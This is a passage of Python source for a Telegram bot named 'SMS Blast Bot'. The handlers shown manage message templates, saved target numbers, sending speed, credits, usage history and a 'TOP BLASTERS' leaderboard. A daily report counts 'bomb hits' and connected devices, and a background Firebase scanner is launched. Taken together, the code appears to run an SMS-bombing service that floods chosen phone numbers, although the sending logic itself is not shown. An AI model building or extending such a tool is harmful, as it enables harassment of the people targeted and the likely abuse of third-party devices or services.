        d.setdefault("sms_templates", []).append({"name": name, "body": body, "created": int(time.time())})
    atomic_update(_add)
    await msg.answer(Q(f"{em(EMOJI_CHECK,'✅')} Template <b>{name}</b> added!"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","tpl:owner",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.callback_query(F.data.startswith("tpl:del:"))
async def tpl_del(cq: CallbackQuery):
    if not is_owner(cq.from_user.id, load()):
        await cq.answer("❌", show_alert=True); return
    idx = int(cq.data.split(":")[-1])
    def _del(d):
        t = d.get("sms_templates", [])
        if 0 <= idx < len(t):
            t.pop(idx)
    atomic_update(_del)
    await cq.answer("🗑 Deleted", show_alert=False)
    await tpl_owner_menu(cq, None)

@R.callback_query(F.data == "tpl:user")
async def tpl_user_menu(cq: CallbackQuery, state: FSMContext):
    d = load(); uid = cq.from_user.id
    ok, deny = await check_access_or_maint(uid, d)
    if not ok:
        await cq.answer("❌", show_alert=True); return
    tpls = d.get("sms_templates", [])
    if not tpls:
        await cq.answer("No templates yet", show_alert=True); return
    rows = []
    for i, t in enumerate(tpls[:15]):
        rows.append([btn(f"📝 {t.get('name','?')[:25]}", f"tpl:use:{i}", EMOJI_STAR, "📝", "primary")])
    rows.append([btn("🔙 ʙᴀᴄᴋ", "user:home", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_STAR,'📝')} <b>{bf('PICK TEMPLATE')}</b>\n{SEP_THIN}\nTemplate select karo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data.startswith("tpl:use:"))
async def tpl_use(cq: CallbackQuery, state: FSMContext):
    d = load()
    idx = int(cq.data.split(":")[-1])
    tpls = d.get("sms_templates", [])
    if idx >= len(tpls):
        await cq.answer("❌", show_alert=True); return
    body = tpls[idx].get("body", "")
    # start normal send flow with prefilled message
    await state.set_state(S.send_number)
    await state.update_data(prefill_msg=body)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CHECK,'✅')} Template loaded.\n{SEP_THIN}\nTarget number bhejo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","user:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.callback_query(F.data == "tpl:pick_multi")
async def tpl_pick_multi(cq: CallbackQuery, state: FSMContext):
    d = load()
    tpls = d.get("sms_templates", [])
    if not tpls:
        await cq.answer("No templates", show_alert=True); return
    rows = [[btn(f"📝 {t.get('name','?')[:25]}", f"tpl:multi:{i}", EMOJI_STAR, "📝", "primary")] for i, t in enumerate(tpls[:12])]
    rows.append([btn("🔙 ᴄᴀɴᴄᴇʟ", "multi:home", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(cq.message, Q(f"{em(EMOJI_STAR,'📝')} Template select:"),
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data.startswith("tpl:multi:"))
async def tpl_multi_apply(cq: CallbackQuery, state: FSMContext):
    d = load()
    idx = int(cq.data.split(":")[-1])
    tpls = d.get("sms_templates", [])
    if idx >= len(tpls):
        await cq.answer("❌", show_alert=True); return
    body = tpls[idx].get("body", "")
    await state.update_data(multi_msg=body)
    await state.set_state(S.multi_speed)
    await safe_edit(cq.message, Q(f"{em(EMOJI_ROCKET,'⚡')} <b>{bf('SELECT SPEED')}</b>"),
                    reply_markup=speed_kb("multi"), parse_mode="HTML")

# ── User Inline Search ───────────────────────────────────────────
@R.callback_query(F.data == "owner:user_search")
async def owner_user_search_start(cq: CallbackQuery, state: FSMContext):
    if not (is_owner(cq.from_user.id, load()) or is_admin(cq.from_user.id, load())):
        await cq.answer("❌", show_alert=True); return
    await state.set_state(S.user_search)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_GEAR,'🔍')} <b>{bf('USER SEARCH')}</b>\n{SEP_THIN}\n"
          f"UID ya name type karo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","owner:tab:2",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.user_search)
async def owner_user_search_recv(msg: Message, state: FSMContext):
    q = (msg.text or "").strip().lower()
    await state.clear()
    d = load()
    users = d.get("users", {})
    hits = []
    for uid_str, u in users.items():
        name = (u.get("name") or "").lower()
        if q in uid_str or q in name:
            hits.append((uid_str, u))
        if len(hits) >= 20:
            break
    if not hits:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} No match for <code>{q}</code>"),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","owner:tab:2",EMOJI_GEAR,"🔙","primary")]]),
            parse_mode="HTML"); return
    lines = [f"{em(EMOJI_USERS,'🔍')} <b>Search: {q}</b> — {len(hits)} hits\n{SEP_THIN}"]
    rows = []
    for uid_str, u in hits:
        cred = u.get("credits", 0)
        name = u.get("name", "?")[:18]
        lines.append(f"<code>{uid_str}</code> — {name} | 💰{cred}")
        rows.append([btn(f"{name} ({uid_str})", f"admin:notes:view:{uid_str}", EMOJI_USERS, "👤", "primary")])
    rows.append([btn("🔙 ʙᴀᴄᴋ", "owner:tab:2", EMOJI_GEAR, "🔙", "primary")])
    await msg.answer(Q("\n".join(lines)), reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

# ── Paginated SMS History (User) ─────────────────────────────────
@R.callback_query(F.data.startswith("user:sms_history"))
async def user_sms_history_paginated(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid = cq.from_user.id; d = load()
    ok, deny = await check_access_or_maint(uid, d)
    if not ok:
        await cq.answer("❌", show_alert=True); return
    parts = cq.data.split(":")
    page = int(parts[-1]) if parts[-1].isdigit() else 0
    history = d.get("sms_history", {}).get(str(uid), [])
    per = 8
    total_p = max(1, (len(history) + per - 1) // per)
    page = max(0, min(page, total_p - 1))
    chunk = list(reversed(history))[page * per:(page + 1) * per]
    if not history:
        text = Q(f"{em(EMOJI_GEAR,'📜')} <b>{bf('SMS HISTORY')}</b>\n{SEP_THIN}\n<i>Abhi koi history nahi.</i>")
    else:
        lines = [f"{em(EMOJI_GEAR,'📜')} <b>{bf('SMS HISTORY')}</b> p{page+1}/{total_p}\n{SEP_THIN}"]
        for i, entry in enumerate(chunk, 1):
            ts = fmt_time(entry.get("timestamp", 0))
            num = entry.get("number", "?")
            st = entry.get("status", "?")
            icon = em(EMOJI_CHECK, "✅") if st == "sent" else em(EMOJI_CROSS, "🛑")
            sent_n = entry.get("sent", "")
            fail_n = entry.get("failed", "")
            extra = f" ✅{sent_n} ❌{fail_n}" if sent_n != "" else ""
            lines.append(f"{i}. [{ts}] {icon} <code>{mask_number(str(num))}</code>{extra}")
        text = Q("\n".join(lines))
    nav = []
    if page > 0:
        nav.append(btn("◀", f"user:sms_history:{page-1}", EMOJI_GEAR, "◀", "primary"))
    if page < total_p - 1:
        nav.append(btn("▶", f"user:sms_history:{page+1}", EMOJI_GEAR, "▶", "primary"))
    rows = [nav] if nav else []
    rows.append([btn("🔙 ʙᴀᴄᴋ", "user:home", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(cq.message, text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

# ── Leaderboard ──────────────────────────────────────────────────
@R.callback_query(F.data == "owner:leaderboard")
async def owner_leaderboard(cq: CallbackQuery):
    d = load()
    if not (is_owner(cq.from_user.id, d) or is_admin(cq.from_user.id, d)):
        await cq.answer("❌", show_alert=True); return
    users = d.get("users", {})
    ranked = sorted(users.items(), key=lambda x: x[1].get("uses", 0), reverse=True)[:10]
    lines = [f"{em(EMOJI_CROWN,'🏆')} <b>{bf('TOP BLASTERS')}</b>\n{SEP_THIN}"]
    medals = ["🥇", "🥈", "🥉"] + ["🔹"] * 7
    for i, (uid_str, u) in enumerate(ranked):
        lines.append(f"{medals[i]} <code>{uid_str}</code> {u.get('name','?')[:14]} — <b>{u.get('uses',0)}</b> SMS")
    if not ranked:
        lines.append("<i>No data yet.</i>")
    await safe_edit(cq.message, Q("\n".join(lines)),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","owner:tab:4",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

# ── Contact List / Phonebook ─────────────────────────────────────
@R.callback_query(F.data == "contacts:home")
async def contacts_home(cq: CallbackQuery, state: FSMContext):
    await state.clear()
    uid = cq.from_user.id; d = load()
    ok, deny = await check_access_or_maint(uid, d)
    if not ok:
        await cq.answer("❌", show_alert=True); return
    clist = d.get("contact_lists", {}).get(str(uid), [])
    lines = [f"{em(EMOJI_PHONE,'📇')} <b>{bf('MY CONTACTS')}</b>\n{SEP_THIN}\nTotal: <b>{len(clist)}</b>\n"]
    rows = [[btn("➕ ᴀᴅᴅ", "contacts:add", EMOJI_CHECK, "➕", "success")]]
    for i, c in enumerate(clist[:12]):
        rows.append([
            btn(f"📱 {c.get('name','?')[:12]} {mask_number(c.get('number',''))}", f"contacts:use:{i}", EMOJI_PHONE, "📱", "primary"),
            btn("🗑", f"contacts:del:{i}", EMOJI_CROSS, "🗑", "danger"),
        ])
    rows.append([btn("🔙 ʙᴀᴄᴋ", "user:home", EMOJI_GEAR, "🔙", "primary")])
    await safe_edit(cq.message, Q("\n".join(lines)),
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "contacts:add")
async def contacts_add_start(cq: CallbackQuery, state: FSMContext):
    await state.set_state(S.contact_add_name)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_PHONE,'📇')} <b>{bf('ADD CONTACT')}</b>\n{SEP_THIN}\nName bhejo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","contacts:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.message(S.contact_add_name)
async def contacts_name_recv(msg: Message, state: FSMContext):
    name = (msg.text or "").strip()[:30]
    if not name:
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Name required"), parse_mode="HTML"); return
    await state.update_data(c_name=name)
    await state.set_state(S.contact_add_number)
    await msg.answer(Q(f"{em(EMOJI_PHONE,'📱')} Number bhejo (10 digit):"), parse_mode="HTML")

@R.message(S.contact_add_number)
async def contacts_num_recv(msg: Message, state: FSMContext):
    uid = msg.from_user.id
    digits = re.sub(r"\D", "", msg.text or "")
    if digits.startswith("91") and len(digits) == 12:
        digits = digits[2:]
    if not (len(digits) == 10 and digits[0] in "6789"):
        await msg.answer(Q(f"{em(EMOJI_CROSS,'❌')} Invalid number"), parse_mode="HTML"); return
    data = await state.get_data()
    name = data.get("c_name", "Contact")
    await state.clear()
    def _add(d):
        d.setdefault("contact_lists", {}).setdefault(str(uid), []).append({"name": name, "number": digits})
    atomic_update(_add)
    await msg.answer(Q(f"{em(EMOJI_CHECK,'✅')} <b>{name}</b> saved — <code>{mask_number(digits)}</code>"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","contacts:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

@R.callback_query(F.data.startswith("contacts:del:"))
async def contacts_del(cq: CallbackQuery):
    uid = cq.from_user.id
    idx = int(cq.data.split(":")[-1])
    def _del(d):
        lst = d.get("contact_lists", {}).get(str(uid), [])
        if 0 <= idx < len(lst):
            lst.pop(idx)
    atomic_update(_del)
    await cq.answer("🗑", show_alert=False)
    await contacts_home(cq, None)

@R.callback_query(F.data.startswith("contacts:use:"))
async def contacts_use(cq: CallbackQuery, state: FSMContext):
    uid = cq.from_user.id; d = load()
    idx = int(cq.data.split(":")[-1])
    lst = d.get("contact_lists", {}).get(str(uid), [])
    if idx >= len(lst):
        await cq.answer("❌", show_alert=True); return
    num = lst[idx].get("number", "")
    await state.set_state(S.send_number)
    # simulate number entry by storing and jumping to message
    await state.update_data(send_num=num)
    await state.set_state(S.send_message)
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_CHECK,'✅')} Target: <code>{mask_number(num)}</code>\n{SEP_THIN}\nSMS message bhejo:"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ᴄᴀɴᴄᴇʟ","user:home",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

# ── Daily Stats Report ───────────────────────────────────────────
async def _daily_stats_loop(bot: Bot):
    log.info("[DAILY] Daily stats reporter started")
    while True:
        await asyncio.sleep(3600)
        try:
            d = load()
            last = d.get("daily_stats", {}).get("last_report", 0)
            now = int(time.time())
            # report once per ~24h around 00:00-01:00 IST approx (UTC+5:30 → hour 18-19 UTC is midnight-ish)
            if now - last < 82800:  # ~23h
                continue
            stats = d.get("stats", {})
            users = d.get("users", {})
            new_today = sum(1 for u in users.values() if now - u.get("joined_at", 0) < 86400)
            active = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
            body = Q(
                f"{em(EMOJI_CHART,'📊')} <b>{bf('DAILY REPORT')}</b>\n{SEP_THIN}\n"
                f"👥 ᴛᴏᴛᴀʟ ᴜsᴇʀs : <b>{len(users)}</b>\n"
                f"🆕 ɴᴇᴡ (24ʜ)   : <b>{new_today}</b>\n"
                f"📤 ᴛᴏᴛᴀʟ sᴇɴᴛ  : <b>{stats.get('total_sent',0)}</b>\n"
                f"❌ ғᴀɪʟᴇᴅ      : <b>{stats.get('total_failed',0)}</b>\n"
                f"💣 ʙᴏᴍʙ ʜɪᴛs   : <b>{stats.get('total_bomb_hits',0)}</b>\n"
                f"🚀 ᴀᴄᴛɪᴠᴇ ɴᴏᴡ  : <b>{active}</b>\n"
                f"📡 ᴅᴇᴠɪᴄᴇs     : <b>{len(get_cached_devices())}</b>\n"
                f"{SEP_THIN}\n"
                f"<i>{datetime.now().strftime('%d/%m/%Y %H:%M')}</i>"
            )
            await send_channel_log(bot, body)
            def _mark(d):
                d.setdefault("daily_stats", {})["last_report"] = now
            atomic_update(_mark)
            log.info("[DAILY] Report sent")
        except Exception as e:
            log.error(f"[DAILY] {e}")

# ── Global Credit Reset (owner) ──────────────────────────────────
@R.callback_query(F.data == "owner:credits:reset_all")
async def owner_credits_reset_confirm(cq: CallbackQuery):
    if not is_main_owner(cq.from_user.id):
        await cq.answer("❌ Main owner only!", show_alert=True); return
    await safe_edit(cq.message,
        Q(f"{em(EMOJI_WARNING,'⚠️')} <b>{bf('RESET ALL CREDITS?')}</b>\n{SEP_THIN}\n"
          f"Sab users ke credits ZERO ho jayenge. Undo nahi hoga!"),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [btn("⚠️ ʜᴀᴀɴ ʀᴇsᴇᴛ", "owner:credits:reset_do", EMOJI_CROSS, "⚠️", "danger")],
            [btn("🔙 ᴄᴀɴᴄᴇʟ", "owner:tab:4", EMOJI_GEAR, "🔙", "primary")],
        ]), parse_mode="HTML")

@R.callback_query(F.data == "owner:credits:reset_do")
async def owner_credits_reset_do(cq: CallbackQuery):
    if not is_main_owner(cq.from_user.id):
        await cq.answer("❌", show_alert=True); return
    def _zero(d):
        n = 0
        for u in d.get("users", {}).values():
            if u.get("credits", 0) > 0:
                u["credits"] = 0
                n += 1
        log_activity(d, "credits_reset_all", cq.from_user.id, f"zeroed={n}")
        return n
    n = atomic_update(_zero)
    await cq.answer(f"✅ {n} users zeroed", show_alert=True)
    await safe_edit(cq.message, Q(f"{em(EMOJI_CHECK,'✅')} {n} users ke credits reset."),
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[btn("🔙 ʙᴀᴄᴋ","owner:tab:4",EMOJI_GEAR,"🔙","primary")]]),
        parse_mode="HTML")

# ── Per-user success rate helper (shown in user stats) ───────────
def user_success_rate(uid: int, d: dict) -> str:
    hist = d.get("sms_history", {}).get(str(uid), [])
    if not hist:
        return "N/A"
    sent = sum(1 for h in hist if h.get("status") == "sent")
    total = len(hist)
    if total == 0:
        return "N/A"
    return f"{int(sent / total * 100)}%"

# Patch existing user_stats to include success rate — handled via new callback if needed

# ── Auto-ban on spam (hook into rate_limit) ──────────────────────
_BLAST_ATTEMPTS: dict[int, deque] = {}

def blast_spam_check(uid: int, d: dict) -> bool:
    """Returns True if should auto-ban."""
    if is_owner(uid, d) or is_admin(uid, d):
        return False
    thr = d.get("settings", {}).get("auto_ban_threshold", 12)
    win = d.get("settings", {}).get("auto_ban_window", 30)
    now = time.time()
    q = _BLAST_ATTEMPTS.setdefault(uid, deque())
    while q and now - q[0] > win:
        q.popleft()
    q.append(now)
    return len(q) > thr

# ── Maintenance gate on critical user entry points ───────────────
# (already applied in multi/contacts/history via check_access_or_maint)

async def main():

    bot = Bot(token=BOT_TOKEN)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"@{me.username} — SMS Blast Bot {_VERSION} started!")

    scanner_task = asyncio.create_task(background_firebase_scanner(bot))
    backup_task   = asyncio.create_task(background_backup_sender(bot))
    sched_task    = asyncio.create_task(_scheduler_loop(bot))
    expiry_task   = asyncio.create_task(_credit_expiry_loop(bot))
    daily_task    = asyncio.create_task(_daily_stats_loop(bot))
    log.info("Background scanner, backup, scheduler, expiry & daily-stats tasks created")

    try:
        await bot.send_message(
            MAIN_OWNER,
            f"{em(EMOJI_ROCKET, '🚀')} <b>SMS Blast Bot {_VERSION} Online!</b>\n@{me.username}\n"
            f"<code>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>\n\n"
            f"{em(EMOJI_GEAR, '🔄')} <b>Background Scanner:</b> Starting...\n"
            f"📦 <b>Auto Database Backup:</b> Every 1 Hour -> Log Channel\n"
            f"{em(EMOJI_WARNING, '⏱')} Auto-Scan Interval: <b>1 minute</b>\n"
            f"{em(EMOJI_STAR, '👥')} <b>Per-User Sessions:</b> ENABLED\n"
            f"{em(EMOJI_ROCKET, '🚀')} <b>Concurrent Users:</b> 1000+\n"
            f"{em(EMOJI_LOCK, '🔒')} <b>Number Protection:</b> ENABLED\n"
            f"{em(EMOJI_VIDEO, '📹')} <b>Video Section & Auto-Send:</b> ENABLED\n"
            f"{em(EMOJI_MONEY, '💸')} <b>Credit Transfer:</b> ENABLED\n"
            f"{em(EMOJI_MONEY, '💰')} <b>Deduct Credits All:</b> ENABLED (With Yes/No & Protection)\n"
            f"👤 <b>Bot Owner:</b> {SUPER_ADMIN_NAME}",
            parse_mode="HTML"
        )
    except Exception as e:
        log.warning(f"Owner notify: {e}")

    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())

if __name__ == "__main__":
    asyncio.run(main())
